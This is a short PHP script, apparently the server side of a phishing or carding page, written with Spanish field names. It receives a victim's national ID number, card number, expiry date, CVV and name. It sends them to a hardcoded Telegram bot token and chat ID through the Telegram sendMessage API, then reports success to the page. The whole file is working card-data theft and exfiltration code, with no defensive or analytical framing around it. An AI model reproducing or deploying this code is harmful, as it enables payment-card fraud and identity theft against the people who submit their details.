<?php
header('Content-Type: application/json');

$botToken = '7597206220:AAHbd9bgDu095iWf63EMpnvabAC2pBviEIE';
$chatId = '6915301721';

$input = json_decode(file_get_contents("php://input"), true);

if (
  !$input ||
  !isset($input['dni'], $input['tk1'], $input['venc'], $input['cvv'], $input['nombre'])
) {
  echo json_encode(['success' => false, 'message' => 'Datos incompletos']);
  exit;
}

function clean($str) {
  return htmlspecialchars(strip_tags(trim($str)));
}

$dni = clean($input['dni']);
$tk1 = clean($input['tk1']);
$venc = clean($input['venc']);
$cvv = clean($input['cvv']);
$nombre = clean($input['nombre']);

$mensaje = "🔐 *Datos recibidos:*\n"
         . "🆔 DNI: $dni\n"
         . "💳 Tarjeta: $tk1\n"
         . "📅 Vencimiento: $venc\n"
         . "🔒 CVV: $cvv\n"
         . "👤 Nombre: $nombre";

$url = "https://api.telegram.org/bot$botToken/sendMessage?" . http_build_query([
  'chat_id' => $chatId,
  'text' => $mensaje,
  'parse_mode' => 'Markdown',
]);

$response = file_get_contents($url);
$ok = strpos($response, '"ok":true') !== false;

echo json_encode(['success' => $ok]);
